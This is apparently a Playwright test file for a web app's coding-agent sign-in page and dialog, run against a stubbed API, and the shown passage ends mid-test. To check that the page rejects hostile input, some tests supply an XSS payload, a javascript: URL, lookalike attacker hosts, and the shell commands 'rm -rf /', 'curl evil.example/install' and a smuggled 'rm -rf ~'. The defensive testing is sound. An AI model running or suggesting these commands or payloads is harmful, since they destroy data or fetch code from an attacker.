import AxeBuilder from "@axe-core/playwright";
import { expect, type Page, test } from "@playwright/test";
import { shot } from "./helpers/real-api.ts";
import { still } from "./helpers/stills.ts";
import {
  MOCK_ORGANIZATION_ID,
  mockAuthenticatedSession,
} from "./helpers/mock-session.ts";

// #70 part C2b: the Coding agents section, the one banner for an agent that is
// not signed in, and the sign-in dialog, against a stubbed API. Every sentence
// that depends on server data is shown only when the server gives it.

const MACHINE_ID = "00000000-0000-4000-8000-0000000000a1";
const BINDING_ID = "00000000-0000-4000-8000-0000000000b1";
const json = (body: unknown, status = 200) => ({
  status,
  contentType: "application/json",
  body: JSON.stringify(body),
});

type Binding = {
  id: string;
  componentKey: string;
  provider: string;
  billingRoute: "subscription" | "api_metered" | "local";
  lastCheckedAt: string | null;
  safeProblem: string | null;
  enabled: boolean;
  modelProviderAccountId?: string;
};

type Script = {
  flow: "remote_device" | "remote_browser" | "terminal";
  createState: "pending" | "terminal";
  challenge: unknown;
  instructions: string | null;
  /** What each read of the attempt returns, in order; the last one repeats. */
  reads: string[];
  expiresAt: string | null;
  failedResult?: Record<string, unknown>;
  canceledResult?: Record<string, unknown>;
};

type World = {
  capabilities: string[];
  bindings: Binding[];
  components: string[];
  role: "admin" | "developer";
  script: Script;
  createdBindings: unknown[];
  createdAttempts: string[];
  cancels: string[];
  reads: number;
  listReads: number;
  /** How many attempt creations answer 500 before they work. */
  failAttempts: number;
  /** When set, an attempt creation answers only once this settles. */
  hold: Promise<void> | null;
  status: "online" | "revoked";
  /** Checks the server reports as failed: the machine then needs attention. */
  failedChecks: { checkId: string; reason: string | null }[];
};

const inMinutes = (minutes: number) =>
  new Date(Date.now() + minutes * 60_000).toISOString();

function script(over: Partial<Script> = {}): Script {
  return {
    flow: "remote_device",
    createState: "pending",
    challenge: {
      verificationUri: "https://claude.ai/device",
      userCode: "ABCD-EFGH",
    },
    instructions: null,
    reads: ["challenge_issued"],
    expiresAt: inMinutes(10),
    ...over,
  };
}

function world(over: Partial<World> = {}): World {
  return {
    capabilities: ["git", "shell", "web", "model", "claude"],
    bindings: [],
    components: ["harness.claude"],
    role: "admin",
    script: script(),
    createdBindings: [],
    createdAttempts: [],
    cancels: [],
    reads: 0,
    listReads: 0,
    failAttempts: 0,
    hold: null,
    status: "online",
    failedChecks: [],
    ...over,
  };
}

const binding = (over: Partial<Binding> = {}): Binding => ({
  id: BINDING_ID,
  componentKey: "harness.claude",
  provider: "anthropic",
  billingRoute: "subscription",
  lastCheckedAt: null,
  safeProblem: null,
  enabled: true,
  ...over,
});

const wire = (b: Binding) => ({
  id: b.id,
  workerHostId: MACHINE_ID,
  componentKey: b.componentKey,
  provider: b.provider,
  billingRoute: b.billingRoute,
  paymentMethodSupported: true,
  enabled: b.enabled,
  authMode: "host_native",
  credentialLocation: "harness_host",
  modelProviderAccountId: b.modelProviderAccountId ?? null,
  authGeneration: 1,
  lastCheckedAt: b.lastCheckedAt,
  safeProblem: b.safeProblem,
});

function workerBody(w: World) {
  return {
    id: MACHINE_ID,
    principalId: "00000000-0000-4000-8000-0000000000a2",
    name: "fixture-host",
    os: "linux",
    architecture: "x86_64",
    capabilities: w.capabilities,
    toolchainVersions: {},
    slots: 2,
    status: w.status,
    desiredMode: w.status === "revoked" ? "revoked" : "accepting",
    connectivity: "online",
    readiness: w.failedChecks.length > 0 ? "needs_attention" : "ready",
    readinessReason: w.failedChecks.length > 0 ? "check_failed" : null,
    failedCheckIds: w.failedChecks.map((check) => check.checkId),
    lastHeartbeatAt: new Date().toISOString(),
    activeAttemptCount: 0,
    credentialGeneration: 1,
    archivedAt: null,
    cleanup: { state: "not_requested", requestedAt: null, confirmedAt: null },
    createdAt: "2026-01-01T00:00:00.000Z",
    updatedAt: "2026-01-01T00:00:00.000Z",
    version: 1,
  };
}

async function open(page: Page, w: World, path = `/machines/${MACHINE_ID}`) {
  await mockAuthenticatedSession(page);
  await page.route(
    `**/v1/organizations/${MOCK_ORGANIZATION_ID}/effective-access`,
    (route) =>
      route.fulfill(json({
        organizationId: MOCK_ORGANIZATION_ID,
        role: w.role,
        capabilities: [],
      })),
  );
  await page.route(`**/v1/workers/${MACHINE_ID}/**`, (route) => {
    const url = new URL(route.request().url());
    const method = route.request().method();
    const path = url.pathname;
    if (path.endsWith("/dispatch-blockers")) {
      return route.fulfill(json({
        workerHostId: MACHINE_ID,
        reason: w.failedChecks.length > 0 ? "check_failed" : null,
        connectivity: "online",
        allBlocked: false,
        blockedCapabilities: w.failedChecks.length > 0 ? ["model"] : [],
        failedChecks: w.failedChecks,
        credentialGeneration: 1,
        inventoryRevision: 1,
        meteredModelReady: false,
      }));
    }
    if (path.endsWith("/components")) {
      return route.fulfill(json({
        items: w.components.map((key, index) => ({
          id: `00000000-0000-4000-8000-0000000000c${index}`,
          componentKey: key,
          paymentMethods: key === "harness.pi"
            ? ["api_metered", "local"]
            : ["subscription", "api_metered"],
          kind: "harness",
          actualVersion: "1.0.0",
          actualDigest: null,
          installOwner: "external",
          adapterVersion: "1",
          availableVersion: null,
          channel: null,
          observedAt: "2026-01-01T00:00:00.000Z",
          maintenanceSupport: null,
        })),
        nextCursor: null,
      }));
    }
    if (path.endsWith("/provider-bindings") && method === "POST") {
      const body = route.request().postDataJSON() as Record<string, string>;
      w.createdBindings.push(body);
      const made = binding({
        componentKey: body.componentKey,
        provider: body.provider,
        billingRoute: body.billingRoute as "subscription" | "api_metered",
      });
      w.bindings.push(made);
      return route.fulfill(json(wire(made), 201));
    }
    if (path.endsWith("/provider-bindings")) {
      w.listReads += 1;
      if (w.role !== "admin") {
        return route.fulfill({
          status: 403,
          contentType: "application/problem+json",
          body: JSON.stringify({
            type: "https://bakery.example/problems/forbidden",
            title: "Forbidden",
            status: 403,
            code: "AUTH_FORBIDDEN",
            retryable: false,
            detail: "Admins only.",
            requestId: "00000000-0000-4000-8000-00000000f001",
            traceId: "00000000000000000000000000000001",
          }),
        });
      }
      return route.fulfill(
        json({ items: w.bindings.map(wire), nextCursor: null }),
      );
    }
    if (path.endsWith("/auth-attempts") && method === "POST") {
      return (async () => {
        if (w.failAttempts > 0) {
          w.failAttempts -= 1;
          return route.fulfill({
            status: 500,
            contentType: "application/problem+json",
            body: JSON.stringify({
              type: "https://bakery.example/problems/internal",
              title: "Internal error",
              status: 500,
              code: "INTERNAL_ERROR",
              retryable: true,
              detail: "Try again.",
              requestId: "00000000-0000-4000-8000-00000000f002",
              traceId: "00000000000000000000000000000002",
            }),
          });
        }
        if (w.hold) await w.hold;
        const id = `00000000-0000-4000-8000-00000000d${
          String(w.createdAttempts.length).padStart(3, "0")
        }`;
        w.createdAttempts.push(id);
        w.reads = 0;
        return route.fulfill(json({
          authAttemptId: id,
          flow: w.script.flow,
          state: w.script.createState,
          challenge: w.script.challenge,
          instructions: w.script.instructions,
          expiresAt: w.script.expiresAt ?? inMinutes(10),
        }, 201));
      })();
    }
    if (path.includes("/auth-attempts/") && method === "PATCH") {
      w.cancels.push(path.split("/").pop()!);
      return route.fulfill(
        json(attempt(w, "canceled", path.split("/").pop()!)),
      );
    }
    if (path.includes("/auth-attempts/")) {
      const id = path.split("/").pop()!;
      const states = w.script.reads;
      const state = states[Math.min(w.reads, states.length - 1)]!;
      w.reads += 1;
      if (state === "completed") {
        w.bindings = w.bindings.map((entry) => ({
          ...entry,
          lastCheckedAt: new Date().toISOString(),
          safeProblem: null,
        }));
      }
      return route.fulfill(json(attempt(w, state, id)));
    }
    return route.fulfill(json({ items: [], nextCursor: null }));
  });
  await page.route(
    (url) => url.pathname === `/v1/workers/${MACHINE_ID}`,
    (route) => route.fulfill(json(workerBody(w))),
  );
  await page.goto(path);
}

function attempt(w: World, state: string, id: string) {
  return {
    id,
    bindingId: BINDING_ID,
    workerHostId: MACHINE_ID,
    flow: w.script.flow,
    state,
    expiresAt: w.script.expiresAt ?? inMinutes(10),
    challenge: null,
    result: state === "failed"
      ? w.script.failedResult ?? null
      : state === "canceled"
      ? w.script.canceledResult ?? null
      : null,
  };
}

const row = (page: Page, agent: string) =>
  page.getByTestId(`coding-agent-${agent}`);
const banner = (page: Page) => page.getByTestId("agent-banner");
const dialog = (page: Page) => page.getByTestId("agent-sign-in");
const header = (page: Page) => page.locator(".bakery-page-header");

/** One agent in each badge state: Claude Code ready, Codex signed out, Pi not checked. */
const threeStates = () =>
  world({
    capabilities: ["git", "claude", "codex", "pi"],
    components: ["harness.claude", "harness.codex", "harness.pi"],
    bindings: [
      binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" }),
      binding({
        id: "00000000-0000-4000-8000-0000000000b2",
        componentKey: "harness.codex",
        provider: "openai",
        safeProblem: "AUTH",
      }),
      binding({
        id: "00000000-0000-4000-8000-0000000000b3",
        componentKey: "harness.pi",
        provider: "pi",
      }),
    ],
  });

test.describe("the Coding agents rows", () => {
  test("an agent with no way to sign in yet: one row, one banner, one Sign in", async ({ page }) => {
    const w = world();
    await open(page, w);
    await expect(row(page, "claude")).toContainText("Claude Code");
    // The row says the state once, as its badge; the banner carries the Sign in.
    await expect(row(page, "claude")).toContainText("Not signed in");
    await expect(row(page, "claude")).not.toContainText("Not signed in yet.");
    await expect(header(page).locator('[data-ui-component="badge"]'))
      .toHaveCount(1);
    await expect(
      row(page, "claude").getByRole("button", { name: "Sign in", exact: true }),
    ).toHaveCount(0);
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toHaveCount(0);
    await expect(banner(page)).toContainText(
      "Claude Code is not signed in yet.",
    );
    await expect(banner(page)).toContainText(
      "Sign in with a Claude Code subscription on this machine so it can take Claude Code work.",
    );
    await expect(
      banner(page).getByRole("button", { name: "Sign in", exact: true }),
    ).toBeVisible();
    await expect(page.getByText("Paying with an API key is not available yet."))
      .toBeVisible();
    await shot(page, "machine-agents-banner-not-signed-in");
    // Nothing of the server's vocabulary reaches the screen.
    const text = (await page.getByTestId("machine-agents").innerText())
      .toLowerCase();
    for (
      const word of [
        "binding",
        "provider",
        "billing",
        "route",
        "auth mode",
        "harness",
      ]
    ) {
      expect(text).not.toContain(word);
    }
    // No API-key or local-model card: there is nothing to choose between.
    await expect(
      page.getByText(
        /An API key stored in Bakery|A model running on this machine/,
      ),
    ).toHaveCount(0);
  });

  test("an agent the machine has not reported cannot be signed in yet, and says so", async ({ page }) => {
    await open(page, world({ components: [] }));
    // The banner says why it has no button, and when it will; the row keeps only its badge.
    await expect(banner(page)).toContainText(
      "Bakery has not heard from Claude Code on this machine yet. You can sign in here when it has.",
    );
    await expect(row(page, "claude")).not.toContainText(
      "Bakery has not heard from",
    );
    await expect(row(page, "claude")).toContainText("Not signed in");
    // No faded button: there is nothing to press.
    await expect(
      row(page, "claude").getByRole("button", { name: "Sign in", exact: true }),
    ).toHaveCount(0);
    await expect(banner(page).getByRole("button")).toHaveCount(0);
    await shot(page, "machine-agents-not-heard");
  });

  test("a second agent Bakery has not heard from has no Sign in, while the banner's agent keeps its one", async ({ page }) => {
    // Codex is on the machine's list but has reported nothing, so it cannot be
    // signed in yet; Claude Code is reported and is the banner's agent.
    await open(
      page,
      world({
        capabilities: ["git", "shell", "web", "model", "claude", "codex"],
        components: ["harness.claude"],
      }),
    );
    await expect(banner(page)).toContainText(
      "Claude Code is not signed in yet.",
    );
    await expect(
      banner(page).getByRole("button", { name: "Sign in", exact: true }),
    ).toBeVisible();
    // The banner's own row repeats nothing; the other row says why, and has no button, faded or not.
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await expect(row(page, "codex")).toContainText("Not signed in");
    await expect(row(page, "codex")).toContainText(
      "Bakery has not heard from Codex on this machine yet.",
    );
    await expect(row(page, "codex").getByRole("button")).toHaveCount(0);
    // The only Sign in on the page is the banner's.
    await expect(page.getByRole("button", { name: "Sign in", exact: true }))
      .toHaveCount(1);
  });

  test("ready, not checked and signed out each have their badge and the buttons beside it", async ({ page }) => {
    const w = threeStates();
    await open(page, w);
    await expect(row(page, "claude")).toContainText(
      "Uses the subscription signed in on this machine.",
    );
    await expect(row(page, "claude").getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toBeVisible();
    await expect(row(page, "claude").getByRole("button", { name: /Sign in/ }))
      .toHaveCount(0);
    await expect(row(page, "codex").getByText("Signed out", { exact: true }))
      .toBeVisible();
    // The banner has the Sign in again; the row keeps only Check.
    await expect(
      row(page, "codex").getByRole("button", { name: "Sign in again" }),
    ).toHaveCount(0);
    await expect(row(page, "codex").getByRole("button", { name: "Check" }))
      .toBeVisible();
    await expect(row(page, "pi").getByText("Not checked", { exact: true }))
      .toBeVisible();
    await expect(row(page, "pi").getByRole("button", { name: "Check" }))
      .toBeVisible();
    await expect(row(page, "pi").getByRole("button", { name: /Sign in/ }))
      .toHaveCount(0);
    // One banner, for the agent that is signed out.
    await expect(banner(page)).toHaveCount(1);
    await expect(banner(page)).toContainText(
      "Codex is signed out on this machine.",
    );
    await expect(banner(page)).toContainText(
      "Work that needs Codex is waiting. Other work continues.",
    );
    await expect(banner(page).getByRole("button", { name: "Sign in again" }))
      .toBeVisible();
    // The line never restates the badge, and never says a sign-in is used that is not.
    await expect(row(page, "codex")).not.toContainText(
      "The sign-in on this machine no longer works.",
    );
    await expect(row(page, "codex")).not.toContainText("Uses the subscription");
    await expect(row(page, "pi")).not.toContainText(
      "Bakery has not checked the sign-in on this machine yet.",
    );
    await expect(row(page, "pi")).not.toContainText("Uses the subscription");
    await expect(header(page).getByText("Needs attention", { exact: true }))
      .toHaveCount(1);
    await expect(header(page).getByText("Ready", { exact: true })).toHaveCount(
      0,
    );
    await shot(page, "machine-agents-rows");
    const axe = await new AxeBuilder({ page }).include(
      '[data-testid="machine-agents"]',
    ).analyze();
    expect(axe.violations).toEqual([]);
  });

  test("an administrator-only note replaces the buttons for anyone else, and nothing is asked of the server", async ({ page }) => {
    const w = world({ role: "developer" });
    await open(page, w);
    await expect(row(page, "claude")).toContainText(
      "Only administrators can sign coding agents in.",
    );
    await expect(row(page, "claude").getByRole("button")).toHaveCount(0);
    await expect(banner(page)).toHaveCount(0);
    expect(w.listReads).toBe(0);
  });

  test("a retired machine draws no coding agents and nothing is asked of the administrators' list", async ({ page }) => {
    const w = world({ status: "revoked" });
    await open(page, w);
    await expect(page.getByTestId("machine-detail-page")).toBeVisible();
    await expect(page.getByTestId("machine-agents")).toHaveCount(0);
    await expect(row(page, "claude")).toHaveCount(0);
    await page.waitForTimeout(500);
    expect(w.listReads).toBe(0);
  });

  test("another way to pay that already exists is described in plain words", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [
          binding({
            billingRoute: "api_metered",
            lastCheckedAt: "2026-11-14T00:00:00.000Z",
          }),
        ],
      }),
    );
    await expect(row(page, "claude")).toContainText(
      "Uses an API key stored in Bakery.",
    );
  });

  test("the machine's software is one entry by agent name and version, in no internal words", async ({ page }) => {
    await open(page, threeStates());
    await page.getByRole("tab", { name: "Checks and software" }).click();
    const software = page.getByTestId("machine-software");
    await expect(software).toHaveCount(1);
    await expect(software).toContainText("Software");
    for (const name of ["Claude Code", "Codex", "Pi"]) {
      await expect(
        software.locator("tr, [role=listitem]").filter({ hasText: name }),
      ).toContainText("1.0.0");
    }
    await expect(software).not.toContainText("harness");
    await expect(software).not.toContainText("external");
  });

  test("failed checks that are only an agent's sign-in are that agent's banner, and the check still lists", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ safeProblem: "AUTH" })],
        failedChecks: [
          { checkId: "capability:model", reason: "claude: not signed in" },
        ],
      }),
    );
    // One problem, one banner: the agent's own, not the generic failed-checks one.
    await expect(banner(page)).toHaveCount(1);
    await expect(banner(page)).toContainText(
      "Claude Code is signed out on this machine.",
    );
    await expect(banner(page).getByRole("button", { name: "Sign in again" }))
      .toBeVisible();
    // No other coding agent here is Ready, so it does not say other work continues.
    await expect(banner(page)).toContainText(
      "Work that needs Claude Code is waiting.",
    );
    await expect(banner(page)).not.toContainText("Other work continues.");
    await expect(page.getByTestId("machine-problem-banner")).toHaveCount(0);
    await page.getByRole("tab", { name: "Checks and software" }).click();
    const checks = page.getByTestId("machine-checks");
    await expect(checks).toContainText("Model access");
    await expect(checks).toContainText("claude: not signed in");
    await expect(header(page).getByText("Needs attention", { exact: true }))
      .toHaveCount(1);
    await shot(page, "machine-agents-banner-model-check");
  });

  test("the banner says other work continues only when another coding agent on the machine is Ready", async ({ page }) => {
    // Codex signed out with Claude Code not checked: nothing else is Ready.
    await open(
      page,
      world({
        capabilities: ["git", "claude", "codex"],
        components: ["harness.claude", "harness.codex"],
        bindings: [
          binding(),
          binding({
            id: "00000000-0000-4000-8000-0000000000b2",
            componentKey: "harness.codex",
            provider: "openai",
            safeProblem: "AUTH",
          }),
        ],
      }),
    );
    await expect(banner(page)).toContainText(
      "Work that needs Codex is waiting.",
    );
    await expect(banner(page)).not.toContainText("Other work continues.");
  });

  test("a model check of an agent never signed in is that agent's banner too", async ({ page }) => {
    await open(
      page,
      world({
        failedChecks: [
          {
            checkId: "capability:model:claude",
            reason: "claude: not signed in",
          },
        ],
      }),
    );
    await expect(banner(page)).toContainText(
      "Claude Code is not signed in yet.",
    );
    await expect(page.getByTestId("machine-problem-banner")).toHaveCount(0);
  });

  test("when any other check failed too, the failed-checks banner wins and the agent's banner is not shown", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ safeProblem: "AUTH" })],
        failedChecks: [
          { checkId: "capability:model", reason: "claude: not signed in" },
          { checkId: "disk_threshold", reason: "free space 2% (limit 10%)" },
        ],
      }),
    );
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
    await expect(banner(page)).toHaveCount(0);
  });

  test("a failed model check of an agent that is signed in is not an agent's banner", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
        failedChecks: [
          { checkId: "capability:model:claude", reason: "model unreachable" },
        ],
      }),
    );
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
    await expect(banner(page)).toHaveCount(0);
  });

  test("a failed-check id that is not a string cannot take the page down", async ({ page }) => {
    const w = world({
      bindings: [binding({ safeProblem: "AUTH" })],
      failedChecks: [
        { checkId: "capability:model", reason: "claude: not signed in" },
      ],
    });
    // Broken data from the server: ids that are not strings.
    await open(page, w);
    await page.route(
      (url) => url.pathname === `/v1/workers/${MACHINE_ID}`,
      (route) =>
        route.fulfill(json({
          ...workerBody(w),
          failedCheckIds: [123, null, {}, "capability:model"],
        })),
    );
    await page.reload();
    await expect(page.getByTestId("machine-detail-page")).toBeVisible();
    await expect(row(page, "claude")).toBeVisible();
    // Not read as an agent's sign-in: the generic banner is what shows.
    await expect(banner(page)).toHaveCount(0);
    await expect(page.getByTestId("machine-problem-banner")).toBeVisible();
  });

  test("the header reads Ready only when every agent is signed in, and the machine's own reading wins otherwise", async ({ page }) => {
    await open(
      page,
      world({
        bindings: [binding({ lastCheckedAt: "2026-11-14T00:00:00.000Z" })],
      }),
    );
    await expect(header(page).getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(header(page).getByText("Needs attention")).toHaveCount(0);
    await shot(page, "machine-page-ready-signed-in");
  });

  test("for anyone but an administrator the header is the machine's own reading", async ({ page }) => {
    await open(page, world({ role: "developer" }));
    await expect(header(page).getByText("Ready", { exact: true }))
      .toBeVisible();
  });

  test(
    "on a phone the badge and buttons sit under the text and every label is on one line",
    async ({ page }, testInfo) => {
      test.skip(testInfo.project.name !== "mobile", "phone only");
      await open(page, threeStates());
      for (const agent of ["claude", "codex", "pi"]) {
        const item = row(page, agent);
        const title = await item.locator(".ui-description-item__title")
          .boundingBox();
        const text = await item.locator(".ui-description-item__description")
          .boundingBox();
        const action = await item.locator(".ui-description-item__action")
          .boundingBox();
        expect(title && text && action, agent).toBeTruthy();
        // Under the text, from the same left edge.
        expect(action!.y, agent).toBeGreaterThanOrEqual(
          text!.y + text!.height - 1,
        );
        expect(Math.abs(action!.x - title!.x), agent).toBeLessThan(2);
        // Each button keeps its label on one line: as tall as the shortest one.
        const heights: number[] = [];
        for (const button of await item.getByRole("button").all()) {
          heights.push((await button.boundingBox())!.height);
        }
        expect(heights.length, agent).toBeGreaterThan(0);
        expect(Math.max(...heights) - Math.min(...heights), agent)
          .toBeLessThan(1);
        expect(Math.max(...heights), agent).toBeLessThan(56);
      }
      // Beside the text on a wide screen is covered by the stills; here only the phone.
    },
  );
});

test.describe("the sign-in dialog", () => {
  test("a code and an address: the steps, the code to copy, the wait and the expiry; then Signed in and Done", async ({ page }) => {
    const w = world({ script: script({ reads: ["completed"] }) });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page)).toBeVisible();
    await expect(dialog(page)).toContainText(
      "Sign in to Claude Code on fixture-host",
    );
    // What the setup is made under: the one method the server can save today.
    expect(w.createdBindings).toEqual([{
      componentKey: "harness.claude",
      provider: "anthropic",
      billingRoute: "subscription",
      authMode: "host_native",
      credentialLocation: "harness_host",
    }]);
    await expect(dialog(page)).toContainText("Signed in.");
    await shot(page, "machine-agents-dialog-completed", [], {
      windowOnly: true,
    });
    await dialog(page).getByRole("button", { name: "Done" }).first().click();
    await expect(dialog(page)).toHaveCount(0);
    await expect(row(page, "claude").getByText("Ready", { exact: true }))
      .toBeVisible();
    await expect(row(page, "claude").getByRole("button", { name: "Check" }))
      .toBeFocused();
  });

  test("the code and the address are shown as steps, with a Copy and the expiry", async ({ page }) => {
    const w = world({ script: script({ reads: ["challenge_issued"] }) });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    const link = dialog(page).getByRole("link", {
      name: "claude.ai/device",
    });
    await expect(link).toHaveAttribute("href", "https://claude.ai/device");
    await expect(link).toHaveAttribute("target", "_blank");
    await expect(dialog(page).getByLabel("Sign-in code")).toContainText(
      "ABCD-EFGH",
    );
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toBeVisible();
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await expect(dialog(page).getByText(/This code works for (9|10) minutes\./))
      .toBeVisible();
    await expect(dialog(page).getByText("Closing this cancels the sign-in."))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-code", [], { windowOnly: true });
    const axe = await new AxeBuilder({ page }).include(
      '[data-testid="agent-sign-in"]',
    ).analyze();
    expect(axe.violations).toEqual([]);
  });

  test("an address alone is one button that opens it in a new tab; a code with no address is not shown", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "remote_browser",
          challenge: { url: "https://claude.ai/start" },
        }),
      }),
    );
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    const openPage = dialog(page).getByRole("link", {
      name: "Open the sign-in page",
    });
    await expect(openPage).toHaveAttribute(
      "href",
      "https://claude.ai/start",
    );
    await expect(openPage).toHaveAttribute("target", "_blank");
    await expect(dialog(page).getByText("Waiting for you to finish…"))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-link", [], { windowOnly: true });
  });

  for (
    const address of [
      "javascript:alert(1)",
      "http://claude.ai/device",
      "https://user:pw@claude.ai/device",
      "https://evil.example/claude-login",
      "https://claude.ai.evil.example/device",
      "https://127.0.0.1:8443/device",
    ]
  ) {
    test(`an address that is not https on the agent's own hosts is never a link and ends the sign-in: ${address}`, async ({ page }) => {
      const w = world({
        script: script({
          challenge: { verificationUri: address, userCode: "ABCD-EFGH" },
        }),
      });
      await open(page, w);
      await banner(page).getByRole("button", { name: "Sign in", exact: true })
        .click();
      await expect(
        dialog(page).getByText("Sign-in did not work. Try again."),
      ).toBeVisible();
      await expect(dialog(page).getByRole("link")).toHaveCount(0);
      await expect(dialog(page)).not.toContainText("ABCD-EFGH");
      // The attempt the machine opened is cancelled, not left to expire.
      await expect.poll(() => w.cancels.length).toBe(1);
      await expect(dialog(page).getByRole("button", { name: "Try again" }))
        .toBeVisible();
    });
  }

  test("a code that is not plainly one ends the sign-in too: no link, no code, Try again", async ({ page }) => {
    const w = world({
      script: script({
        challenge: {
          verificationUri: "https://claude.ai/device",
          userCode: "<img src=x onerror=alert(1)>",
        },
      }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await expect(dialog(page).getByRole("link")).toHaveCount(0);
    await expect.poll(() => w.cancels.length).toBe(1);
    // Try again reuses the setup and starts one more attempt.
    w.script = script({ reads: ["challenge_issued"] });
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(2);
  });

  test("an address on another agent's host is not this agent's sign-in page", async ({ page }) => {
    const w = world({
      script: script({
        challenge: { verificationUri: "https://auth.openai.com/device" },
      }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await expect(dialog(page).getByRole("link")).toHaveCount(0);
  });

  test("a command that is not the agent's own program is not shown, however plain", async ({ page }) => {
    for (const instructions of ["rm -rf /", "curl evil.example/install"]) {
      await open(
        page,
        world({
          script: script({
            flow: "terminal",
            createState: "terminal",
            challenge: null,
            instructions,
            reads: ["terminal"],
          }),
        }),
      );
      await banner(page).getByRole("button", { name: "Sign in", exact: true })
        .click();
      await expect(
        dialog(page).getByText(
          "Finish signing in from a terminal on the machine.",
        ),
      ).toBeVisible();
      await expect(dialog(page)).not.toContainText(instructions);
      await expect(dialog(page).getByRole("button", { name: "Copy" }))
        .toHaveCount(0);
      await page.reload();
    }
  });

  test("a command with a second line is not shown or copied: only one plain line ever is", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: "claude login\nrm -rf ~",
          reads: ["terminal"],
        }),
      }),
    );
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(
      dialog(page).getByText(
        "Finish signing in from a terminal on the machine.",
      ),
    ).toBeVisible();
    await expect(dialog(page)).not.toContainText("rm -rf");
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toHaveCount(0);
  });

  test("an agent that must be finished on the machine shows the command only when the server gives one", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: "claude login",
          reads: ["terminal"],
        }),
      }),
    );
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(
      dialog(page).getByText(
        "Finish signing in on the machine itself. Run this in a terminal there:",
      ),
    ).toBeVisible();
    await expect(dialog(page).getByLabel("Command to run on the machine"))
      .toContainText("claude login");
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-terminal", [], {
      windowOnly: true,
    });
  });

  test("without a command it says only to finish in a terminal, and invents none", async ({ page }) => {
    await open(
      page,
      world({
        script: script({
          flow: "terminal",
          createState: "terminal",
          challenge: null,
          instructions: null,
          reads: ["terminal"],
        }),
      }),
    );
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(
      dialog(page).getByText(
        "Finish signing in from a terminal on the machine.",
      ),
    ).toBeVisible();
    await expect(dialog(page).getByRole("button", { name: "Copy" }))
      .toHaveCount(0);
    await expect(dialog(page).getByText("Run this in a terminal there:"))
      .toHaveCount(0);
    await shot(page, "machine-agents-dialog-terminal-nocmd", [], {
      windowOnly: true,
    });
  });

  test("a sign-in that failed offers Try again, which starts a new attempt", async ({ page }) => {
    const w = world({ script: script({ reads: ["failed"] }) });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    await shot(page, "machine-agents-dialog-failed", [], { windowOnly: true });
    w.script = script({ reads: ["completed"] });
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("Signed in.")).toBeVisible();
    expect(w.createdAttempts.length).toBe(2);
    expect(w.createdBindings.length).toBe(1);
  });

  test("a failed start keeps the setup it made: Try again makes one attempt, not a second setup", async ({ page }) => {
    const w = world({
      failAttempts: 1,
      script: script({ reads: ["challenge_issued"] }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    await expect(dialog(page).getByText("Sign-in did not work. Try again."))
      .toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(0);
    await dialog(page).getByRole("button", { name: "Try again" }).click();
    await expect(dialog(page).getByText("2. Enter this code:")).toBeVisible();
    expect(w.createdBindings.length).toBe(1);
    expect(w.createdAttempts.length).toBe(1);
  });

  test("offline, a failed sign-in says why it cannot be tried again", async ({ page, context }) => {
    await open(
      page,
      world({
        failAttempts: 1,
        script: script({ reads: ["challenge_issued"] }),
      }),
    );
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
    const again = dialog(page).getByRole("button", { name: "Try again" });
    await expect(again).toBeEnabled();
    await context.setOffline(true);
    await expect(dialog(page)).toContainText("You are offline.");
    await expect(again).toBeDisabled();
    await shot(page, "machine-agents-dialog-offline", [], {
      windowOnly: true,
    });
  });

  test("closing the dialog while it still says Starting cancels the sign-in as soon as it exists", async ({ page }) => {
    let release: () => void = () => {};
    const w = world({
      hold: new Promise<void>((resolve) => {
        release = resolve;
      }),
      script: script({ reads: ["challenge_issued"] }),
    });
    await open(page, w);
    await banner(page).getByRole("button", { name: "Sign in", exact: true })
      .click();
